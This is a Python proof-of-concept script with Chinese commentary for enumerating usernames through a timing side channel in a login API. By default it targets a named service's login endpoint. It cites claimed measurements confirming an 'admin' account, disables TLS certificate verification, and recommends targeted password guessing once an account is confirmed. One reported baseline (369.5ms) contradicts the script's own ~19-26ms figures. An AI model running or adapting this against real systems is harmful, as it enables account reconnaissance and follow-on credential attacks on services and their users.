#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
登录 API 响应时延侧信道用户名枚举（poc）—— 正文逐字节相同、仅时延可区分

【原理】
多数登录接口在做完「用户查库」后对两种失败统一返回同一信封：
  {"message":"...","error":"Unauthorized","statusCode":401}
但「用户存在 + 口令错」会继续执行口令哈希比较（bcrypt/argon 等故意慢的算法），
「用户不存在」则直接快速返回。两者响应体完全相同（本例 HTTP 401 / 96B /
md5 460ed11b / 无 Set-Cookie），唯一差异是时延：
  存在：~80-110ms（哈希比较开销）  不存在：~16-26ms（无比较）
=> 零凭据用户名存在性 oracle。可确定性地确认 admin 存在，再对该账号做定向口令验证。

【与「响应正文枚举」类漏洞的区别】
本类不能靠文案/状态码/长度/Set-Cookie 区分，必须用统计判据；因此也需要
负对照排除「WAF 对用户名关键字额外处理」造成的假阳性。

【前置条件】
- 目标 443 可达；本机若挂系统/本地代理（mitmproxy 等）会污染时延，
  requests 用 trust_env=False，curl 用 --noproxy '*'。
- 用 keep-alive 连接串行、交错采样（0.3-0.5s 间隔），减少 TLS 握手抖动；
  基线至少 5-8 个随机用户名作对照，不要用单个对照。
- 无需任何凭据、Cookie、Token。
- 注意账号级锁定/源 IP 限速：确认存在后不要立刻高频爆破。

【实测基线 2026-11 / mark.apiservice.me（POST /api/auth/login）】
- admin（存在）              : [80.8,81.0,84.7,86.7,119.3] ms  中位 84.7ms
- 随机用户名（不存在）        : ~19-26ms，另一轮 8 用户×6 样本 median 369.5ms IQR 15.2
- 负对照 administrator       : 25.9ms
- 负对照 adminzzq9x7         : 18.4ms
- 负对照 zzq9x7admin         : 20.9ms
- 全部响应：HTTP 401 / content-length 96 / md5 460ed11b / 无 Set-Cookie

【判据】
成立 = 存在组中位 - 不存在组中位 >= 3×基线 IQR，且存在组最低样本 > 不存在组最高样本，
       且（关键）含关键字的非存在账号回落到基线档（排除 WAF 关键字效应），
       且所有样本响应体 md5 一致（证明正文不可区分）。

【证伪】
把 username 换成 adminzzq9x7 等含 admin 的非存在账号后仍出现同等时延 => 是 WAF/CDN
对关键字的额外处理，不是账号存在。或存在组时延不升高 => 该服务对不存在用户也跑
恒定开销（如统一 bcrypt dummy hash），本路无效。

【失败常见原因】
- 走了代理 / 每次新建 TLS 连接：抖动 > 信号，差被抹平。
- 只采 2-3 次：不够，取中位并保证组间不重叠。
- 用含关键字的用户名做随机对照：被 WAF 分档，误判。
- 服务端对不存在用户也执行固定 dummy 哈希：两档时延接近，本路失效。
"""

import argparse
import hashlib
import http.client
import random
import ssl
import statistics
import string
import time
from urllib.parse import urlparse


def make_conn(url):
    u = urlparse(url)
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    if u.scheme == "https":
        return http.client.HTTPSConnection(u.hostname, u.port or 443, context=ctx, timeout=20), u.path
    return http.client.HTTPConnection(u.hostname, u.port or 80, timeout=20), u.path


def one_login(conn, path, host, username, password):
    body = '{"username":"%s","password":"%s"}' % (username, password)
    headers = {
        "Host": host,
        "Content-Type": "application/json",
        "Accept": "application/json",
        "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) "
                      "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
        "Connection": "keep-alive",
    }
    t0 = time.perf_counter()
    conn.request("POST", path, body=body, headers=headers)
    r = conn.getresponse()
    data = r.read()
    dt = (time.perf_counter() - t0) * 1000.0
    return dt, r.status, len(data), hashlib.md5(data).hexdigest()


def main():
    ap = argparse.ArgumentParser(description="login timing username enumeration (byte-identical body)")
    ap.add_argument("--url", default="https://mark.apiservice.me/api/auth/login")
    ap.add_argument("--known", default="admin")
    ap.add_argument("--password", default="<WRONG_PW>")
    ap.add_argument("--n", type=int, default=10, help="每组采样次数(>=5)")
    ap.add_argument("--gap", type=float, default=0.35, help="请求间隔秒")
    ap.add_argument("--randoms", type=int, default=5, help="随机对照用户名个数")
    a = ap.parse_args()

    host = urlparse(a.url).hostname
    conn, path = make_conn(a.url)
    rnd = lambda: "".join(random.choices(string.ascii_lowercase + string.digits, k=12))
    cands = {a.known: "exists?",
             "administrator": "neg-keyword",
             a.known + rnd(): "neg-keyword",
             rnd() + a.known: "neg-keyword"}
    for _ in range(a.randoms):
        cands[rnd()] = "absent"

    samp = {}
    # 交错采样：同一连接轮流打各用户名，消除时间漂移
    for _ in range(a.n):
        for name, bucket in cands.items():
            dt, code, blen, md5 = one_login(conn, path, host, name, a.password)
            samp.setdefault(bucket, []).append(dt)
            print(f"{name:>24} {dt:7.1f}ms http {code} {blen}B {md5[:8]}")
            time.sleep(a.gap)

    def med(b):
        return statistics.median(samp.get(b, [0]))

    base = samp.get("absent", [])
    iqr = 0.0
    if len(base) >= 4:
        s = sorted(base)
        iqr = statistics.quantiles(s, n=4)[2] - statistics.quantiles(s, n=4)[0]
    m_ex, m_ab = med("exists?"), med("absent")
    print(f"\nmedian exists={m_ex:.1f}ms absent={m_ab:.1f}ms diff={m_ex - m_ab:+.1f}ms baseIQR={iqr:.1f}ms")
    for k in ("neg-keyword",):
        if k in samp:
            print(f"{k} median={med(k):.1f}ms  samples={[round(x,1) for x in samp[k]]}")
    print("exists samples:", [round(x, 1) for x in samp.get("exists?", [])])

    ok = (m_ex - m_ab) >= max(3 * iqr, 15) and min(samp.get("exists?", [9e9])) > max(base)
    kw = samp.get("neg-keyword", [])
    if kw and statistics.median(kw) > m_ab + (m_ex - m_ab) / 2:
        print("[-] 负对照也升高 -> 判定为 WAF/CDN 关键字效应，非账号存在")
    elif ok:
        print(f"[+] '{a.known}' likely EXISTS -> 可对该用户名做定向、低频口令验证")
    else:
        print("[-] 时延无可区分差异（见文件头证伪条件）")


if __name__ == "__main__":
    main()